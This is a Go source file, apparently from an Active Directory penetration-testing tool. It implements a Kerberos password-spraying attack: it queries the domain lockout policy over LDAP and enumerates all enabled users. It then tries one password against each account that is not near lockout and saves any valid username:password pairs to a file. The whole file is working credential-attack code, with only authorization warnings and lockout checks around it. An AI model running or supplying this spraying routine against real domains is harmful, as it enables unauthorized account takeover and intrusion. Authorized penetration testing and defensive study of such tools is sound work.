package kerberos

import (
	"fmt"
	"strings"
	"time"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// PasswordSpray performs a safe Kerberos-based password spraying attack
func PasswordSpray(password string, delayMs int) error {
	output.PrintHeader("Password Spraying Attack")
	output.PrintWarning("⚠️  WARNING: This will attempt authentication against domain users")
	output.PrintWarning("⚠️  Only use with explicit authorization!")
	fmt.Println()

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Step 1: Get lockout policy
	output.PrintInfo("Step 1: Checking domain lockout policy...")
	lockoutThreshold := getLockoutThreshold(ctx)

	if lockoutThreshold > 0 {
		output.PrintWarning("Lockout Threshold: %d failed attempts", lockoutThreshold)
		output.PrintInfo("Safety: Will skip users with badPwdCount >= %d", lockoutThreshold-2)
	} else {
		output.PrintSuccess("No lockout policy configured (unlimited attempts)")
	}
	fmt.Println()

	// Step 2: Enumerate enabled users
	output.PrintInfo("Step 2: Enumerating enabled domain users...")

	users, err := getEnabledUsers(ctx)
	if err != nil {
		return fmt.Errorf("failed to enumerate users: %w", err)
	}

	if len(users) == 0 {
		output.PrintWarning("No users found to spray")
		return nil
	}

	output.PrintSuccess("Found %d enabled users", len(users))
	fmt.Println()

	// Step 3: Check badPwdCount for users
	output.PrintInfo("Step 3: Checking badPwdCount for all users...")

	safeThreshold := 1
	if lockoutThreshold > 0 {
		safeThreshold = max(1, lockoutThreshold-2) // Safety margin of 2
	}

	safeUsers, riskyUsers := filterUsersByBadPwdCount(ctx, users, safeThreshold)

	output.PrintSuccess("Safe users (badPwdCount < %d): %d", safeThreshold, len(safeUsers))
	if len(riskyUsers) > 0 {
		output.PrintWarning("Risky users (badPwdCount >= %d): %d - WILL BE SKIPPED", safeThreshold, len(riskyUsers))
	}
	fmt.Println()

	if len(safeUsers) == 0 {
		output.PrintError("No safe users to spray")
		return nil
	}

	// Step 4: Perform the spray
	output.PrintInfo("Step 4: Spraying %d users with Kerberos AS-REQ...", len(safeUsers))
	fmt.Println()

	var validCreds []string
	tested := 0
	skipped := 0

	for _, username := range safeUsers {
		// Check badPwdCount before each attempt
		badPwd := getUserBadPwdCount(ctx, username)
		if badPwd >= safeThreshold {
			output.PrintWarning("SKIP %s: badPwdCount=%d", username, badPwd)
			skipped++
			continue
		}

		tested++
		output.PrintVerbose("Testing %d/%d: %s (badPwdCount=%d)", tested, len(safeUsers), username, badPwd)

		// Try Kerberos authentication
		success, err := tryKerberosAuth(ctx, username, password)
		if err != nil {
			output.PrintVerbose("Error for %s: %v", username, err)
		}

		if success {
			output.PrintSuccess("✓ VALID CREDENTIALS: %s:%s", username, password)
			validCreds = append(validCreds, fmt.Sprintf("%s:%s", username, password))
		}

		// Delay between attempts
		if delayMs > 0 && tested < len(safeUsers) {
			time.Sleep(time.Duration(delayMs) * time.Millisecond)
		}
	}

	// Summary
	fmt.Println()
	output.PrintHeader("Password Spray Summary")
	fmt.Printf("    Users tested: %d\n", tested)
	fmt.Printf("    Users skipped: %d\n", skipped)
	fmt.Printf("    Valid credentials: %d\n", len(validCreds))

	if len(validCreds) > 0 {
		fmt.Println()
		output.PrintSuccess("Found valid credentials:")
		for _, cred := range validCreds {
			fmt.Printf("    %s\n", cred)
		}

		// Save to file
		filename := fmt.Sprintf("spray_valid_%s.txt", time.Now().Format("20060102_150405"))
		if err := output.SaveToFile(filename, validCreds); err != nil {
			output.PrintError("Failed to save credentials: %v", err)
		}
	}

	return nil
}

// getLockoutThreshold retrieves the domain lockout threshold
func getLockoutThreshold(ctx *auth.Context) int {
	filter := "(objectClass=domain)"
	attributes := []string{"lockoutThreshold"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return 0
	}

	if len(result.Entries) == 0 {
		return 0
	}

	thresholdStr := result.Entries[0].GetAttributeValue("lockoutThreshold")
	if thresholdStr == "" {
		return 0
	}

	var threshold int
	fmt.Sscanf(thresholdStr, "%d", &threshold)
	return threshold
}

// getEnabledUsers retrieves all enabled user accounts
func getEnabledUsers(ctx *auth.Context) ([]string, error) {
	// Filter for enabled users (not disabled: !(userAccountControl:1.2.840.113556.1.4.803:=2))
	filter := "(&(objectClass=user)(objectCategory=person)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))"
	attributes := []string{"sAMAccountName"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return nil, err
	}

	var users []string
	for _, entry := range result.Entries {
		username := entry.GetAttributeValue("sAMAccountName")

		// Skip computer accounts (end with $)
		if strings.HasSuffix(username, "$") {
			continue
		}

		// Skip built-in accounts
		if strings.EqualFold(username, "krbtgt") || strings.EqualFold(username, "Guest") {
			continue
		}

		users = append(users, username)
	}

	return users, nil
}

// filterUsersByBadPwdCount separates users into safe and risky based on badPwdCount
func filterUsersByBadPwdCount(ctx *auth.Context, users []string, threshold int) (safe, risky []string) {
	for _, username := range users {
		badPwd := getUserBadPwdCount(ctx, username)

		if badPwd >= threshold {
			risky = append(risky, username)
		} else {
			safe = append(safe, username)
		}
	}

	return safe, risky
}

// getUserBadPwdCount retrieves the badPwdCount for a specific user
func getUserBadPwdCount(ctx *auth.Context, username string) int {
	filter := fmt.Sprintf("(sAMAccountName=%s)", username)
	attributes := []string{"badPwdCount"}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil || len(result.Entries) == 0 {
		return 0
	}

	badPwdStr := result.Entries[0].GetAttributeValue("badPwdCount")
	if badPwdStr == "" {
		return 0
	}

	var badPwd int
	fmt.Sscanf(badPwdStr, "%d", &badPwd)
	return badPwd
}

// tryKerberosAuth attempts Kerberos authentication for a user
func tryKerberosAuth(ctx *auth.Context, username, password string) (bool, error) {
	// Create Kerberos client configuration
	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = strings.ToUpper(ctx.Domain)
	krb5conf.Realms = []config.Realm{
		{
			Realm: strings.ToUpper(ctx.Domain),
			KDC:   []string{ctx.DomainController + ":88"},
		},
	}

	// Create Kerberos client
	cl := client.NewWithPassword(
		username,
		strings.ToUpper(ctx.Domain),
		password,
		krb5conf,
		client.DisablePAFXFAST(true),
	)

	// Attempt login
	err := cl.Login()
	if err != nil {
		// Check if it's a wrong password error or something else
		if strings.Contains(err.Error(), "KDC_ERR_PREAUTH_FAILED") ||
			strings.Contains(err.Error(), "KRB_AP_ERR_BAD_INTEGRITY") {
			// Wrong password
			return false, nil
		}
		// Other error
		return false, err
	}

	// Successful authentication
	return true, nil
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}
